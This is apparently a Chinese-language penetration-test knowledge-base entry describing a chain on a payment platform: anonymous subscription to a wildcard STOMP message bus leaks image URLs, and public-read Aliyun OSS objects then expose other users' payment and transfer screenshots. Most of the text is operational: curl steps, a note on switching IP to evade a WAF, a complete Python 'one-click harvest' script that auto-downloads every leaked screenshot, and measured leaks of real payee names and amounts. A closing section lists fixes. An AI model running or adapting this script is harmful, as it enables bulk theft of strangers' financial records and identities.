# acemd 匿名 STOMP 总线泄露 fileUrlList → OSS 对象匿名公读 → 批量拖取他人支付/转账凭证截图

关联：总线订阅本体 kb 39629 / 39630；OSS 对象级公读与 CORS 通配 kb 39638；
通用 STOMP 客户端要点 kb 34。本条只记「链」：总线给 key，OSS 给内容。

## 0. 前置条件

- 零账号 / 零 Cookie / 零 Token / 零签名 URL / 任意 Origin（实测 `Origin: https://evil.example` 被接受）。
- 必须直连：`curl --noproxy '*'`；python `requests.Session(); s.trust_env = False`、`verify=False`。
- 目标形态：`{BASE} = http://<网关host>/websocket/public`（Spring SockJS + STOMP 1.1，xhr-polling / eventsource 传输）。
- 该桶：`https://<bucket>.oss-accelerate.aliyuncs.com`，桶 ACL 私有、对象 public-read。
- WAF 注意：2026-11-19 07:48 UTC 起该主机对本平台出口全路径 405（阿里云 WAF），HTTPS 410。复现需换未封出口 IP。

## 1. 总线判据（四步，缺一不成立）

```bash
H='http://<HOST>'
SESS=abcd1234; U='artex-<任意随机>'
B="$H/websocket/public/000/$SESS"

# 1) 端点存活，且 origins 通配
curl -s --noproxy '*' "$H/websocket/public/info"
# 200 {"websocket":true,"origins":["*:*"],"cookie_needed":true,"entropy":...}

# 2) 协议闸门只认 uuid 查询参数
curl -s --noproxy '*' -m 3 -H 'Origin: https://evil.example' "$B/eventsource?uuid=$U"
# 200，首帧 data: o  ；去掉 uuid -> 401 {"code":500,"message":"当前请求协议已失效..."}

# 3) 匿名 CONNECT + 通配订阅（SockJS 的 body 必须是 JSON 数组，帧以 \x00 结尾）
curl -s --noproxy '*' -X POST "$B/xhr_send?uuid=$U" \
  -H 'Origin: https://evil.example' -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '["CONNECT\naccept-version:1.1,1.0\nheart-beat:0,0\nhost:acemd\n\n\u0000"]'
# 204，事件流回 a["CONNECTED\nversion:1.1\n...\n\u0000"]

curl -s --noproxy '*' -X POST "$B/xhr_send?uuid=$U" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '["SUBSCRIBE\nid:s1\ndestination:/topic/**\nack:auto\n\n\u0000","SUBSCRIBE\nid:s2\ndestination:/user/topic/**\nack:auto\n\n\u0000"]'

# 4) 同一 eventsource 流持续读 data: a["MESSAGE\n..."] —— 见下节提取
```

实测 destination 分布（75s / 225 帧）：`/user/topic/order-notice/<orderId>`、`/topic/reply/<orderId>`、
`/user/topic/reply/<orderId>`、`notice-overall`。正文含实名收款人、收款渠道、金额，以及 IMG 消息的 `fileUrlList`。

## 2. MESSAGE 里长这样（IMG 支付截图消息）

```json
{"orderId":"<orderId>","uidFrom":"<uid>","nameFrom":"<昵称>","contentType":"IMG",
 "fileUrlList":["https://<bucket>.oss-accelerate.aliyuncs.com/wallet/order-pay/<uid>/<yyyymmdd>/<hash>.jpg"],
 "uid":"<会话uuid>"}
```

文本消息同样有价值（判据样本，姓名已脱敏）：

- 「买家注意：必须使用【黄**】实名认证的支付宝账户进行付款【1**元】，如使用他人支付宝账户进行付款，订单将无法完成！」
- 「卖家注意核对，如对方不是用【吴**】的微信账户转过来的钱，请拒绝发货！」
- 「必须使用【张**】的银行卡账户进行付款【2**元】」

## 3. 对象匿名下载判据

```bash
# 桶级：期望 403（桶私有，不是结论）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' "https://<bucket>.oss-accelerate.aliyuncs.com/?list-type=2&max-keys=10"

# 对象级 oracle：随机 key 404 NoSuchKey ⇒ GetObject 已匿名放行
curl -s --noproxy '*' "https://<bucket>.oss-accelerate.aliyuncs.com/wallet/order-pay/zzz-not-exist.webp"

# 真实 key：零 Cookie/零 Authorization/零签名
curl -s --noproxy '*' -o shot.jpg -w '[HTTP %{http_code} ctype=%{content_type} bytes=%{size_download}]\n' \
  "https://<bucket>.oss-accelerate.aliyuncs.com/wallet/order-pay/<uid>/<yyyymmdd>/<hash>.jpg"
file shot.jpg   # JPEG image data ... width=1260, height=2800, software=Android ...（真实手机截图）
```

判据：12 个 URL 全部 200；`image/jpeg|png`；50,296–360,760 B；尺寸含 720x1612 / 1228x1772 / 1260x2800 / 1320x2868。
桶级 ACL 仍私有（不能列、不能写），但**对象级按 URL 公读**，且响应带 `Access-Control-Allow-Origin: *`。

## 4. 一键采集脚本

保存为 `stomp_fileurllist_oss_harvest.py`，`python3 stomp_fileurllist_oss_harvest.py http://<HOST> ./harvest 120`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""匿名 STOMP 总线订阅 -> 提取聊天 IMG 消息的 fileUrlList -> 匿名 GET 下载他人支付凭证截图。
只读：不做 SEND，不遍历桶。用法: python3 x.py http://HOST [outdir] [seconds]"""
import json, os, random, string, sys, threading, time
import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1").rstrip("/")
OUT  = sys.argv[2] if len(sys.argv) > 2 else "harvest"
SECS = int(sys.argv[3]) if len(sys.argv) > 3 else 120

SESS = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
UUID = "artex-%d" % int(time.time() * 1000)
P    = "%s/websocket/public/000/%s" % (BASE, SESS)
HDR  = {"Origin": "https://evil.example", "Content-Type": "application/json;charset=UTF-8"}

s = requests.Session()
s.trust_env = False          # 关键：不经系统代理，否则代理页会造成假 403/假 200

def frame(cmd, hdr=None, body=""):
    return cmd + "\n" + "".join("%s:%s\n" % kv for kv in (hdr or {}).items()) + "\n" + body + "\x00"

def send(frames):
    return s.post(P + "/xhr_send", params={"uuid": UUID},
                  data=json.dumps(frames), headers=HDR, timeout=20)

urls = set()

def reader():
    r = s.get(P + "/eventsource", params={"uuid": UUID},
              headers={"Origin": HDR["Origin"]}, stream=True, timeout=SECS + 120)
    print("[*] eventsource HTTP %s %s" % (r.status_code, r.headers.get("content-type")))
    for line in r.iter_lines(decode_unicode=True):
        if not line or not line.startswith("data:"):
            continue
        p = line[5:].strip()
        if p in ("o", "h") or not p.startswith("a"):
            continue
        try:
            msgs = json.loads(p[1:])
        except Exception:
            continue
        for m in msgs:
            if "fileUrlList" not in m:
                continue
            try:
                obj = json.loads(m.replace("\x00", ""))
            except Exception:
                continue
            for u in obj.get("fileUrlList") or []:
                if u in urls:
                    continue
                urls.add(u)
                print("[+] %s" % u)
                os.makedirs(OUT, exist_ok=True)
                fn = os.path.join(OUT, u.rsplit("/", 1)[-1])
                try:
                    rr = s.get(u, timeout=30)     # trust_env=False -> 直连 OSS
                    with open(fn, "wb") as f:
                        f.write(rr.content)
                    print("    -> HTTP %s %s %sB" % (rr.status_code,
                           rr.headers.get("Content-Type"), len(rr.content)))
                except Exception as e:
                    print("    -> ERR %s" % e)

threading.Thread(target=reader, daemon=True).start()
time.sleep(2)                                                  # 先让 eventsource 建会话
print("[*] CONNECT", send([frame("CONNECT",
      {"accept-version": "1.1,1.0", "heart-beat": "0,0", "host": "acemd"})]).status_code)
time.sleep(1)
for d in ("/topic/**", "/user/topic/**"):
    print("[*] SUBSCRIBE %s" % d, send([frame("SUBSCRIBE",
          {"id": d, "destination": d, "ack": "auto"})]).status_code)
time.sleep(SECS)
print("[*] done, unique object urls = %d" % len(urls))
```

## 5. 影响面（实测统计，姓名已脱敏）

- 75s 窗口 225 帧 MESSAGE：`/user/topic/order-notice/*` 111、`/topic/reply/*` 60、`/user/topic/reply/*` 53、`notice-overall` 1。
- 去重后 19 个真实收款人姓名 × 20 个 orderId × {微信 / 支付宝 / 银行卡} = 39 组记录；订单金额去重 56 组（77 / 100 / 110 / 200 / 500 / 2000 / 5002 / 7900 / 11675 元等 24 档）；昵称 85 个。
- 20 条 IMG 消息引用 12 个唯一对象 URL，逐个匿名 GET **12/12 200**。
- 正则命中：手机号 / 银行卡号 / 身份证 / 链上地址 / 邮箱均为 0（泄露面集中在实名+渠道+金额+截图，不是全字段）。
- 定性：非预期数据库/业务数据访问中的**读**面 —— 持续、实时、无需交互、可无限重放；写面未触及（禁止 SEND 注入真实会话）。

## 6. 证伪条件（否则不要定罪）

- 匿名 CONNECT 被拒；或订阅 `/topic/**`、`/user/topic/**` 30s 内 0 条 MESSAGE；
- 或 MESSAGE 里从不出现 fileUrlList；
- 或这些对象 URL 在无签名/无 Referer 请求下返回 403 AccessDenied / 404。

## 7. 修复方向

- 游客端点不得允许通配 destination；按 principal 做 destination ACL（`/user/<uuid>/**` 自作用域），禁止 `/topic/**` 裸订阅；
- 去掉 `?uuid=` 旁路协议过滤器的设计，游客会话必须服务端签发且绑定来源；
- 消息体不下发 OSS 原始直链，改发服务端短时效代理 URL / 预签名 URL；
- 桶对象统一 private，禁用匿名 GetObject 与 CORS `*`。